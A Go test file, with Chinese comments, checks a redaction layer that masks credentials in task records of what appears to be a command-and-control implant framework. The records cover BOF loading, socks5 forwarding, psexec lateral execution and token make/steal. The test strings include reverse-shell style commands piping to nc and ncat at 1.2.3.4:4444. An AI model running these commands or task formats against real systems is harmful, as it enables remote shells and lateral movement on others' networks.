package taskredact

import (
	"strings"
	"testing"
)

func TestStripCredentialsKeepsStructure(t *testing.T) {
	cases := []struct {
		typ     string
		content string
		want    string
	}{
		// 0xA8 的 BOF 参数正文换成字节数占位（"AAAA" 解 base64 为 3 字节）。
		{"0xA8", "1.2.3.4:27003|abcdef0123456789abcdef0123456789|bof|go|AAAA", "1.2.3.4:27003|***|bof|go|<已隐藏 3 字节>"},
		// 非 BOF 插件的参数是操作员写的参数字符串，摘要要展示它，不摘。
		{"0xA8", "1.2.3.4:27003|abcdef0123456789abcdef0123456789|elf|sh|-c id", "1.2.3.4:27003|***|elf|sh|-c id"},
		{"0xA5", "1.2.3.4:27003|abcdef0123456789abcdef0123456789|a.txt|/tmp", "1.2.3.4:27003|***|a.txt|/tmp"},
		{"0xA6", "1.2.3.4:27003|abcdef0123456789abcdef0123456789|/tmp/a.txt", "1.2.3.4:27003|***|/tmp/a.txt"},
		{"0xA3", "addr|route|abcdef0123456789abcdef0123456789|1234|sha", "addr|route|***|1234|sha"},
		{"0xB4", "addr|route|abcdef0123456789abcdef0123456789|1234|sha", "addr|route|***|1234|sha"},
		{"0xB3", "ws://x|0123456789abcdef0123456789abcdef|/bin/sh", "ws://x|***|/bin/sh"},
		// 0xB5：前两段（ws 地址 + 转发 key）都掩码，目标/转发 ID 保留。
		{"0xB5", "ws://x|fedcba9876543210|127.0.0.1:3389|fwd-1", "***|***|127.0.0.1:3389|fwd-1"},
		// 0xB5 六段：第 5/6 段（模式/传输方式）是枚举值，保留。
		{"0xB5", "ws://x|fedcba9876543210|-|fwd-1|socks5|lateral", "***|***|-|fwd-1|socks5|lateral"},
		{"0xA1", "whoami", "whoami"},
	}
	for _, tc := range cases {
		if got := StripCredentials(tc.typ, tc.content); got != tc.want {
			t.Errorf("StripCredentials(%s) = %q，期望 %q", tc.typ, got, tc.want)
		}
	}
}

// 段位不足到凭据所在下标时，内容里没有凭据可脱，原样返回。
func TestStripCredentialsMalformed(t *testing.T) {
	if got := StripCredentials("0xA3", "addr|route"); got != "addr|route" {
		t.Errorf("段位不足时内容被改写：%q", got)
	}
	if got := StripCredentials("0xA8", ""); got != "" {
		t.Errorf("空内容被改写：%q", got)
	}
	// 凭据段存在但整体格式异常时，仍 MUST 把凭据摘掉。
	if got := StripCredentials("0xA8", "addr|cred"); got != "addr|***" {
		t.Errorf("格式异常时凭据未脱敏：%q", got)
	}
}

// 落库副本再经展示脱敏，结果必须与直接展示原文一致。
func TestStripThenDisplayMatchesDirectDisplay(t *testing.T) {
	cases := []struct {
		typ     string
		content string
	}{
		{"0xA8", "1.2.3.4:27003|abcdef0123456789abcdef0123456789|bof|go|QUJD"},
		{"0xA8", "1.2.3.4:27003|abcdef0123456789abcdef0123456789|elf|sh|-c id"},
		{"0xA5", "1.2.3.4:27003|abcdef0123456789abcdef0123456789|a.txt|/tmp"},
		{"0xA6", "1.2.3.4:27003|abcdef0123456789abcdef0123456789|/tmp/a.txt"},
		{"0xA3", "addr|route|abcdef0123456789abcdef0123456789|1234|sha"},
		{"0xB4", "addr|route|abcdef0123456789abcdef0123456789|1234|sha"},
		{"0xB3", "ws://x|0123456789abcdef0123456789abcdef|/bin/sh"},
		{"0xB5", "ws://x|fedcba9876543210|127.0.0.1:3389|fwd-1"},
		{"0xB5", "ws://x|fedcba9876543210|-|fwd-1|port|direct"},
	}
	for _, tc := range cases {
		direct := ForDisplay(tc.typ, tc.content)
		viaStore := ForDisplay(tc.typ, StripCredentials(tc.typ, tc.content))
		if direct != viaStore {
			t.Errorf("%s 展示结果不一致：直接 %q，经落库副本 %q", tc.typ, direct, viaStore)
		}
	}
}

// 凭据本体不得出现在任何展示结果里。
func TestForDisplayNeverLeaksCredential(t *testing.T) {
	const cred = "abcdef0123456789abcdef0123456789"
	cases := []struct {
		typ     string
		content string
	}{
		{"0xA8", "1.2.3.4:27003|" + cred + "|bof|go|QUJD"},
		{"0xA5", "1.2.3.4:27003|" + cred + "|a.txt|/tmp"},
		{"0xA6", "1.2.3.4:27003|" + cred + "|/tmp/a.txt"},
		{"0xA3", "addr|route|" + cred + "|1234|sha"},
		{"0xB4", "addr|route|" + cred + "|1234|sha"},
		{"0xB3", "ws://x|" + cred + "|/bin/sh"},
	}
	for _, tc := range cases {
		got := ForDisplay(tc.typ, StripCredentials(tc.typ, tc.content))
		if contains(got, cred) {
			t.Errorf("%s 展示结果泄露凭据：%q", tc.typ, got)
		}
	}
}

// 落库副本 MUST NOT 保留 BOF 的参数正文，只保留字节数。
func TestStripCredentialsRemovesBOFParamBody(t *testing.T) {
	const body = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5eg=="
	content := "1.2.3.4:27003|abcdef0123456789abcdef0123456789|bof|go|" + body
	got := StripCredentials("0xA8", content)
	if contains(got, body) {
		t.Errorf("落库副本保留了 BOF 参数正文：%q", got)
	}
	if contains(got, "QUJDREVG") {
		t.Errorf("落库副本保留了参数正文的片段：%q", got)
	}
	if !contains(got, "已隐藏") {
		t.Errorf("落库副本没有保留字节数占位：%q", got)
	}
}

// 字节数占位符必须能被反向读回：落库副本与展示结果里的字节数始终一致。
func TestBOFParamBytesReadsPlaceholder(t *testing.T) {
	const body = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5eg=="
	raw := BOFParamBytes(body)
	masked := bofParamMask(body)
	if got := BOFParamBytes(masked); got != raw {
		t.Errorf("占位符字节数 %d 与原文 %d 不一致（占位符 %q）", got, raw, masked)
	}
	// 脱敏幂等：已是占位符的再脱敏一次不得改变。
	if again := bofParamMask(masked); again != masked {
		t.Errorf("脱敏不幂等：%q → %q", masked, again)
	}
}

// 脱敏后的参数正文仍要能读回字节数：摘要与落库副本口径一致。
func TestStripThenDisplayKeepsBOFByteCount(t *testing.T) {
	const body = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5eg=="
	content := "1.2.3.4:27003|abcdef0123456789abcdef0123456789|bof|go|" + body
	want := BOFParamBytes(body)
	viaStore := ForDisplay("0xA8", StripCredentials("0xA8", content))
	if got := BOFParamBytes(paramOf(viaStore)); got != want {
		t.Errorf("展示结果的字节数 %d 与原文 %d 不一致（%q）", got, want, viaStore)
	}
}

// 内容格式与预期不符时，展示层 MUST NOT 回显原文（fail-closed）。
func TestForDisplayMalformedDoesNotEchoRaw(t *testing.T) {
	const cred = "abcdef0123456789abcdef0123456789"
	cases := []struct {
		typ     string
		content string
	}{
		{"0xA5", "1.2.3.4:27003|" + cred},
		{"0xA6", "1.2.3.4:27003|" + cred},
		{"0xA8", "1.2.3.4:27003|" + cred},
		{"0xB3", "ws://x|" + cred},
		{"0xB5", "ws://x|" + cred},
		{"0xA3", "addr|route|" + cred},
		{"0xB4", "addr|route|" + cred},
	}
	for _, tc := range cases {
		got := ForDisplay(tc.typ, tc.content)
		if contains(got, cred) {
			t.Errorf("%s 格式异常时回显了凭据：%q", tc.typ, got)
		}
		if got == tc.content {
			t.Errorf("%s 格式异常时回显了原文：%q", tc.typ, got)
		}
	}
}

// paramOf 取 0xA8 内容的第 5 段（参数段）。
func paramOf(content string) string {
	parts := splitN(content, "|", 5)
	if len(parts) != 5 {
		return ""
	}
	return parts[4]
}

func splitN(s, sep string, n int) []string {
	out := []string{}
	for len(s) > 0 && len(out) < n-1 {
		i := indexOf(s, sep)
		if i < 0 {
			break
		}
		out = append(out, s[:i])
		s = s[i+len(sep):]
	}
	return append(out, s)
}

func contains(s, sub string) bool {
	return len(sub) > 0 && len(s) >= len(sub) && indexOf(s, sub) >= 0
}

func indexOf(s, sub string) int {
	for i := 0; i+len(sub) <= len(s); i++ {
		if s[i:i+len(sub)] == sub {
			return i
		}
	}
	return -1
}

// TestStripCredentialsMasksIngressCredential 断言 0xA1 命令串里内嵌的
// 反弹接入凭据被掩码，命令的其余部分原样保留。
func TestStripCredentialsMasksIngressCredential(t *testing.T) {
	credential := strings.Repeat("ab", 16)
	content := "printf 'XVB1 " + credential + `\n'; nc 1.2.3.4:4444`

	got := StripCredentials("0xA1", content)
	if strings.Contains(got, credential) {
		t.Fatalf("落库副本里不应出现凭据：%q", got)
	}
	if !strings.Contains(got, "XVB1 "+Mask) {
		t.Fatalf("凭据应被替换为掩码：%q", got)
	}
	// 命令的其余部分保留：操作员仍能看出这条命令连到哪里。
	if !strings.Contains(got, "nc 1.2.3.4:4444") {
		t.Fatalf("命令其余部分应保留：%q", got)
	}
}

// TestForDisplayMasksIngressCredential 断言展示副本同样掩码。
func TestForDisplayMasksIngressCredential(t *testing.T) {
	credential := strings.Repeat("cd", 16)
	content := "printf 'XVB1 " + credential + `\n'; nc 1.2.3.4:4444`

	got := ForDisplay("0xA1", content)
	if strings.Contains(got, credential) {
		t.Fatalf("展示副本里不应出现凭据：%q", got)
	}
}

// TestStripIngressKeepsOrdinaryCommands 断言普通命令串不受影响。
func TestStripIngressKeepsOrdinaryCommands(t *testing.T) {
	for _, content := range []string{
		"whoami",
		"ls -la /tmp",
		"echo hello",
		"grep -r XVB1 /var/log",
		"printf 'XVB1 not-a-credential\\n'",
	} {
		if got := StripCredentials("0xA1", content); got != content {
			t.Fatalf("普通命令不应被改动：输入 %q，输出 %q", content, got)
		}
	}
}

// TestStripIngressMasksWindowsCommand 断言 Windows 形态的反弹命令同样被掩码。
func TestStripIngressMasksWindowsCommand(t *testing.T) {
	credential := strings.Repeat("ef", 16)
	content := `cmd /c "echo XVB1 ` + credential + `| ncat 1.2.3.4:4444"`

	got := StripCredentials("0xA1", content)
	if strings.Contains(got, credential) {
		t.Fatalf("落库副本里不应出现凭据：%q", got)
	}
	if !strings.Contains(got, "ncat 1.2.3.4:4444") {
		t.Fatalf("命令其余部分应保留：%q", got)
	}
}

// TestStripThenDisplayMatchesDirectDisplayForIngress 断言先脱敏再展示
// 与直接展示的结果一致。
func TestStripThenDisplayMatchesDirectDisplayForIngress(t *testing.T) {
	credential := strings.Repeat("12", 16)
	content := "printf 'XVB1 " + credential + `\n'; nc 10.0.0.1:4444`

	direct := ForDisplay("0xA1", content)
	chained := ForDisplay("0xA1", StripCredentials("0xA1", content))
	if direct != chained {
		t.Fatalf("两条路径结果应一致：直接 %q，串联 %q", direct, chained)
	}
}

// TestForwardTaskRedaction 断言 0xB5 的六段口径：前两段（控制 ws 地址与 16 位
// 转发 key）在落库与展示副本里都掩码，第 3–6 段（目标/转发 ID/模式/传输方式）
// 原样保留；四段存量格式同样按「前两段掩码」处理。
func TestForwardTaskRedaction(t *testing.T) {
	wsAddr := "ws://1.2.3.4:27006/proxy/8f3c1d2e"
	key := "fedcba9876543210"
	cases := []string{
		wsAddr + "|" + key + "|127.0.0.1:3389|fwd-1",
		wsAddr + "|" + key + "|127.0.0.1:3389|fwd-1|port|direct",
		wsAddr + "|" + key + "|-|fwd-1|socks5|lateral",
	}
	for _, content := range cases {
		for _, got := range []string{StripCredentials("0xB5", content), ForDisplay("0xB5", content)} {
			if strings.Contains(got, wsAddr) {
				t.Fatalf("0xB5 泄露控制 ws 地址：%q", got)
			}
			if strings.Contains(got, key) {
				t.Fatalf("0xB5 泄露转发 key：%q", got)
			}
			if !strings.HasPrefix(got, Mask+"|"+Mask+"|") {
				t.Fatalf("0xB5 前两段应被掩码：%q", got)
			}
		}
	}
	// 第 3–6 段保留。
	six := wsAddr + "|" + key + "|-|fwd-1|socks5|lateral"
	wantTail := "|-|fwd-1|socks5|lateral"
	for _, got := range []string{StripCredentials("0xB5", six), ForDisplay("0xB5", six)} {
		if !strings.HasSuffix(got, wantTail) {
			t.Fatalf("0xB5 第 3–6 段被破坏：%q", got)
		}
	}
	// 脱敏幂等：先落库再展示的结果与直接展示一致。
	if got, want := ForDisplay("0xB5", StripCredentials("0xB5", six)), ForDisplay("0xB5", six); got != want {
		t.Fatalf("0xB5 两条脱敏路径结果不一致：%q != %q", got, want)
	}
}

// TestLateralTaskRedaction 断言 0xB6 的 relay_key 段在落库与展示中都被掩码。
func TestLateralTaskRedaction(t *testing.T) {
	content := "xtl1|ws|ws://1.2.3.4:27001/lat/x|" + strings.Repeat("ab", 32) + "|" + strings.Repeat("cd", 16) + "|tcp|bind|10.0.0.9:4444|600|5"
	for _, got := range []string{StripCredentials("0xB6", content), ForDisplay("0xB6", content)} {
		if strings.Contains(got, strings.Repeat("ab", 32)) {
			t.Fatalf("0xB6 泄露 relay_key：%q", got)
		}
		if !strings.Contains(got, "|tcp|bind|10.0.0.9:4444|600|5") {
			t.Fatalf("0xB6 脱敏破坏了其余段：%q", got)
		}
	}
	stream := "xtl1|stream|" + strings.Repeat("cd", 16) + "|tcp|bind|10.0.0.9:4444|600|5"
	if got := StripCredentials("0xB6", stream); got != stream {
		t.Fatalf("stream 形式不应被改写：%q", got)
	}
}

// TestLateralExecTaskRedaction 断言 0xB8 的 cred 与 pull_credential 段、
// 0xB9 make 的口令段在落库与展示中都被掩码，其余段保全。
func TestLateralExecTaskRedaction(t *testing.T) {
	content := "xtle1|psexec|10.0.0.9|pw:dXNlcg==:cGFzcw==|1.2.3.4:27003|/r/abc|deadbeefdeadbeefdeadbeefdeadbeef|leaf.exe|abc123|svc1|full|e8e8|"
	for _, got := range []string{StripCredentials("0xB8", content), ForDisplay("0xB8", content)} {
		if strings.Contains(got, "cGFzcw==") || strings.Contains(got, "deadbeefdeadbeef") {
			t.Fatalf("0xB8 泄露凭据：%q", got)
		}
		if !strings.Contains(got, "psexec|10.0.0.9|***|") || !strings.Contains(got, "|***|leaf.exe|abc123|svc1|full|") {
			t.Fatalf("0xB8 脱敏破坏了其余段：%q", got)
		}
	}
	if got := StripCredentials("0xB8", "xtle1|bad"); got != Mask {
		t.Fatalf("格式异常应整体掩码：%q", got)
	}
	make := "make|RE9NXG9wcw==|cGFzc3dvcmQ=|"
	for _, got := range []string{StripCredentials("0xB9", make), ForDisplay("0xB9", make)} {
		if strings.Contains(got, "cGFzc3dvcmQ=") {
			t.Fatalf("0xB9 泄露口令：%q", got)
		}
		if !strings.Contains(got, "make|RE9NXG9wcw==|***|") {
			t.Fatalf("0xB9 脱敏破坏了其余段：%q", got)
		}
	}
	steal := "steal|1234"
	if got := StripCredentials("0xB9", steal); got != steal {
		t.Fatalf("steal 不应被改写：%q", got)
	}
}
